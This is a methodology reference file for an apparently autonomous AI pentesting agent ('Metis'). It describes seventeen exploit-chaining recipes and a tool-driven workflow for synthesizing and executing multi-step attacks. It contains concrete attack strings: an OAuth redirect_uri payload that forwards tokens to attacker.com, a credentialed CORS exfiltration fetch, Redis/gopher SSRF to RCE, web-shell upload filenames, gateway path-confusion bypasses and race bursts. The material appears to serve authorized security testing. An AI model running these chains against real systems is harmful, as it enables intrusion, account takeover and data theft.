---
name: attack_chaining
description: Multi-step exploit chain synthesis and execution combining low-severity primitives into high-impact vulnerabilities (XBOW methodology)
class: attack_chaining
class_registry: false
recipe: none
tier: methodology
display_name: Attack Chaining (Multi-Primitive Exploit Synthesis)
note: Not a vulnerability class — the engine owns chaining (capability lattice + hop library + plan_attack_objective). This file is reference material.
---
# Multi-Step Attack Chaining (XBOW Methodology)

Real-world high-impact vulnerabilities rarely present as standalone, unauthenticated single-step bugs. Like state-of-the-art autonomous systems (XBOW, Google Project Zero Naptime), Metis uses an active **Exploit Primitive Blackboard** (`record_primitive`, `list_primitives`) and **Chain Synthesis Engine** (`synthesize_attack_chains`) to systematically combine lower-severity building blocks into devastating Critical and High vulnerabilities.

## Core Chaining Principles

1. **Primitives Are Stepping Stones, Not Terminal Deliverables**:
   A leaked UUID, an open redirect, a CORS reflection, a file-read path, or an SSRF allowlist restriction are rarely critical on their own. Never dismiss them or file them as isolated Low findings until you have evaluated how they combine with downstream sinks.
2. **Attacker-Acquisition Principle**:
   An IDOR or authorization flaw is only triaged as a high-severity finding when the attacker can realistically acquire the target identifier. Linking a public endpoint leaking UUIDs (`leaked_uuid`) with an object endpoint satisfies the attacker-acquisition requirement and turns a theoretical issue into a confirmed breach.
3. **Automated Blueprint Generation**:
   Whenever multiple primitives or low/medium findings exist, call `synthesize_attack_chains()` to generate concrete, executable multi-hop blueprints.

---

## The 10 Canonical Exploit Chaining Recipes

### 1. Open Redirect -> SSRF Egress Allowlist Bypass (Critical)
- **Component A**: Open redirect (`/redirect?url=...` or `/auth/login?return_to=...`).
- **Component B**: Server-side URL fetcher / webhook / preview sink that restricts destinations to an internal allowlist (e.g. `*.target.local`).
- **Chain Mechanic**: The SSRF sink validates that the input URL begins with `https://target.local/`. It makes the request; the server responds with HTTP 302 pointing to `http://169.254.169.254/latest/meta-data/` or internal service (`http://127.0.0.1:8080`). The HTTP client follows the redirect internally without re-validating the allowlist.
- **Impact**: Full cloud metadata exfiltration (IAM roles, temporary AWS keys) or internal administrative access.

### 2. Open Redirect -> OAuth / OIDC Code & Token Theft (Critical)
- **Component A**: Open redirect on target domain.
- **Component B**: OAuth 2.0 / OIDC `/authorize` endpoint validating `redirect_uri` by domain prefix (`https://target.local/*`).
- **Chain Mechanic**: Inject the open redirect into `redirect_uri`: `https://target.local/oauth/authorize?client_id=...&redirect_uri=https://target.local/redirect?url=https://attacker.com/callback`. The identity provider validates that the domain starts with `target.local`, completes authorization, and sends the authorization code/token to the open redirect, which forwards it to the attacker.
- **Impact**: Full victim Account Takeover (ATO).

### 3. Information Disclosure / Leaked UUID -> IDOR / BOLA (High / Critical)
- **Component A**: Discovery endpoint, public profile list, or debug error leaking victim UUIDs/account numbers (`leaked_uuid`).
- **Component B**: Object endpoint requiring a valid, high-entropy UUID (`/api/orders/{uuid}`, `/api/users/{uuid}/profile`).
- **Chain Mechanic**: Replay the target object request from an unprivileged account (`user_a`), substituting the victim UUID from Component A.
- **Impact**: Cross-tenant data exfiltration or state tampering on endpoints previously dismissed as unguessable.

### 4. Arbitrary File Read (LFI) -> Secret Key Recovery -> Deserialization / Session Forgery RCE (Critical)
- **Component A**: Path traversal / local file inclusion reading application files (`/proc/self/environ`, `.env`, `settings.py`).
- **Component B**: Application framework using signed sessions or deserialization (Flask/Django `SECRET_KEY`, Laravel `APP_KEY`, Express cookie secret).
- **Chain Mechanic**: Use Component A to read the server's configuration and extract cryptographic secrets. Use the recovered secret to sign a forged administrative session cookie or construct a signed Python `pickle` / Ruby `Marshal` / PHP serialization payload.
- **Impact**: Remote Code Execution (RCE) or Full Admin Account Takeover.

### 5. Client-Side Path Traversal (CSPT) -> CSRF Bypass / State Mutation (High)
- **Component A**: Client-side JavaScript fetching dynamic paths from user-controlled parameters (`fetch('/api/user/' + user_input)`).
- **Component B**: Protected administrative API endpoint that requires CSRF tokens or SameSite cookies.
- **Chain Mechanic**: Inject path traversal sequences (`../../api/admin/promote_user`) into the parameter. The browser issues a first-party authenticated request, bypassing CSRF protections because it originates from native application JavaScript.
- **Impact**: Unauthorized administrative state changes.

### 6. CORS Misconfiguration -> Authenticated Cross-Origin Exfiltration (High)
- **Component A**: CORS header reflecting origin (`Access-Control-Allow-Origin: <arbitrary>`) with `Access-Control-Allow-Credentials: true`.
- **Component B**: Authenticated API endpoint exposing PII, billing, or secrets.
- **Chain Mechanic**: Host an attacker page that issues `fetch('<api_url>', {credentials: 'include'})` and sends the parsed JSON back to the attacker.
- **Impact**: Sensitive user data exfiltration across origins.

### 7. Mass Assignment -> Vertical Privilege Escalation (Critical)
- **Component A**: Model schema reflection or error trace showing unmapped administrative fields (`role`, `is_admin`, `tier`).
- **Component B**: User registration, profile update, or order checkout endpoint.
- **Chain Mechanic**: Include `{"role": "admin", "is_admin": true}` in the write payload.
- **Impact**: Elevation of privilege from standard user to system administrator.

### 8. Stored / Reflected XSS -> CSRF Token Theft & Account Takeover (Critical)
- **Component A**: Cross-Site Scripting (XSS) reflection or storage.
- **Component B**: State-changing endpoints protected by anti-CSRF tokens and SameSite cookies.
- **Chain Mechanic**: Inject JavaScript payload that reads the CSRF token from the DOM or `/api/csrf-token` and issues the state-changing request (e.g. changing the victim's email or adding an attacker SSH key) directly from the victim's browser session.
- **Impact**: Complete account takeover bypassing all CSRF defenses.

### 9. SSRF -> Internal Unauthenticated Service -> Remote Code Execution (Critical)
- **Component A**: Server-Side Request Forgery reaching internal network addresses (`127.0.0.1` or `10.0.0.0/8`).
- **Component B**: Internal unauthenticated infrastructure (Redis on port 6379, Memcached on 11211, Docker daemon on 2375, Elasticsearch on 9200).
- **Chain Mechanic**: Use SSRF with protocol smuggling (`gopher://` or raw HTTP request bodies) to write SSH keys or crontab entries to Redis, or deploy a container via Docker API.
- **Impact**: Remote Code Execution on backend infrastructure.

### 10. File Upload -> Path Traversal -> Web Shell Execution (Critical)
- **Component A**: File upload endpoint with weak filename sanitization.
- **Component B**: Directly accessible static asset directory or script execution directory.
- **Chain Mechanic**: Upload file with filename traversal (`../../var/www/html/shell.php` or `test.php%00.png`), bypassing content-type validation while ensuring the web server treats the file as executable script.
- **Impact**: Remote Code Execution via web shell.

### 11. Multi-Step Workflow Step-Skipping -> Financial / State Invariant Violation (Critical)
- **Component A**: Multi-step transaction tracked via `record_workflow_state` (Cart $\rightarrow$ Apply Discount $\rightarrow$ Authorize $\rightarrow$ Capture).
- **Component B**: Final capture or fulfillment endpoint that trusts preceding stage tokens without server-side validation.
- **Chain Mechanic**: Synthesize chain via `synthesize_attack_chains()` to skip payment authorization or replay initial discount parameters across multiple finalize requests.
- **Impact**: Financial fraud, zero-cost purchasing, or unauthorized license activation.

### 12. HTTP Zonal Transmutation -> WAF Inspection Bypass -> Parser Execution (Critical)
- **Component A**: High-impact injection payload (SQLi, Command Injection, LFI, SSTI) blocked by edge WAF on JSON or query string parameters.
- **Component B**: Backend application framework supporting multiple body parsers (multipart, urlencoded, JSON).
- **Chain Mechanic**: Mutate payload with custom evasion encoding and transmute request zone using `repeat_request(request_id, modifications={"transmute_zone": "multipart"})`.
- **Impact**: Complete bypass of perimeter WAF rules and direct execution of injection payloads against backend data stores.

---

### 13. Secondary Trust Domain Infiltration -> Core Service Token Replay / PostgREST Exploitation
- **Component A**: Auxiliary or customer-facing domain (e.g., `billing.domain.com`, `auth.domain.com`) with open registration or auto-confirm (e.g. Supabase, Firebase, Auth0).
- **Component B**: Core application microservices (`api.domain.com`, `eu.domain.com`) or PostgREST database endpoints.
- **Chain Mechanic**: Register an unprivileged account on Component A, mint a platform JWT, and replay it against Component B, or dump tenant data from exposed database tables using PostgREST filters (`/rest/v1/customers?select=*`).
- **Impact**: Cross-tenant data exposure, unauthorized access to internal billing records or infrastructure.

### 14. Webhook Destination Validation Bypass -> Internal Network Reconnaissance / Blind SSRF
- **Component A**: Webhook or integration configuration accepting arbitrary destination URLs, where URL parser accepts internal IP representations (loopback `127.0.0.1`, decimal/octal IP, or label prefix bypass).
- **Component B**: Asynchronous event dispatching system (triggered by site updates, profile changes, exports, invitations, or API key generation).
- **Chain Mechanic**: Configure webhook destination pointing to an internal target or listener. Trigger auxiliary application events or prompt the operator (`wait_for_user`) if licensed events are required.
- **Impact**: Internal network port scanning, cloud metadata access, or remote service exploitation.

### 15. Client-Side Path Traversal (CSPT) -> Web Cache Deception & Session Theft (Critical)
- **Component A**: Client-side fetch or XHR sink where the destination path is derived from URL parameters, hash, or path segments (`fetch('/api/v1/user/' + path)`).
- **Component B**: Caching proxy, CDN, or reverse proxy configured to cache responses matching static asset file extensions (`.css`, `.png`, `.js`, `.ico`).
- **Chain Mechanic**: Inject path traversal into the fetch destination to traverse into a static cacheable extension: `../../api/user/profile/avatar.png` or `../../user/settings.css`. The edge cache stores the authenticated JSON/profile response containing victim bearer tokens, session identifiers, or PII under the static public URL. An unauthenticated attacker accesses the public static URL to retrieve the cached victim credentials.
- **Impact**: Unauthenticated Full Account Takeover (ATO) across all users visiting the trapped page.

### 16. RFC 3986 & URI Parser Differential -> Gateway ACL Bypass -> Admin Execution (High / Critical)
- **Component A**: Reverse proxy, WAF, or API gateway (Envoy, Nginx, Cloudflare) evaluating route-based access control rules (e.g. denying `/admin/*` or `/internal/*`).
- **Component B**: Backend application framework (Spring, Express, Rails, Django) with divergent URI normalization rules.
- **Chain Mechanic**: Identify normalization divergence: URI dot-segment stripping (`/%2e%2e/` or `/foo/..;/admin`), userinfo confusion (`@`), or parameter matrix confusion (`/admin;foo/`). Send requests routed through public gateway: the gateway sees a safe route and allows passage; the backend normalizes the path to the protected administrative controller.
- **Impact**: Complete bypass of API Gateway authorization policies and direct execution of internal endpoints.

### 17. Single-Packet HTTP/2 Concurrency Burst -> State Invariant & Limit Bypass (High / Critical)
- **Component A**: High-concurrency state mutation endpoint (coupon redemption, gift card apply, refund processing, inventory reservation, seat assignment).
- **Component B**: Database transaction isolation without row-level pessimistic locking (`SELECT ... FOR UPDATE`).
- **Chain Mechanic**: Use `send_race_burst(protocol="h2", concurrency=20)` to synchronize 20-30 identical mutation frames into a single TCP packet. All requests hit the application runtime in the same millisecond window, passing balance/redemption validation before the first commit persists.
- **Impact**: Financial double-spending, coupon multiplication, or exceeding allocated license/credit limits.

## Execution Workflow

1. **Publish Primitives**:
   Whenever an agent discovers an open redirect, a leaked identifier, a secret, or a path traversal sink, immediately invoke `record_primitive(primitive_type, value, source_surface, description)`.
2. **Synthesize Candidates (N-Hop Graph & Canonical Recipes)**:
   Invoke `synthesize_attack_chains()` to compute valid chain blueprints. The engine automatically traverses capability state transitions to discover 2-hop, 3-hop, and 4-hop attack sequences, interpolates variable bindings, and attaches `bound_request_templates`.
3. **Execute & Verify Chain (`execute_attack_chain`)**:
   Instead of manually orchestrating complex multi-step HTTP requests:
   - Call `execute_attack_chain(chain_id="chain-...", dry_run=True)` to inspect the resolved request templates and variable extraction mappings.
   - Call `execute_attack_chain(chain_id="chain-...", override_variables={"target_base_url": "https://..."})` to execute the sequence automatically. Metis extracts intermediate tokens, binds parameters into downstream requests, validates step oracles, and generates a complete Markdown reproduction PoC.
4. **Report Consolidated Finding**:
   Report the successful chain via `create_vulnerability_report`:
   - Title: "[Chain] <Step 1 Primitive> to <Terminal Sink> yielding <Impact>" (e.g. "[3-Hop Chain] File Read -> Secret Recovery -> Administrative RCE").
   - Severity: Score the **final impact** (Critical or High), not the initial stepping stone.
   - Evidence: Document each hop and include HTTP request traces generated by `execute_attack_chain`.
   - Link: Invoke `link_primitive_to_vulnerability(primitive_id, report_id)` for provenance tracking.
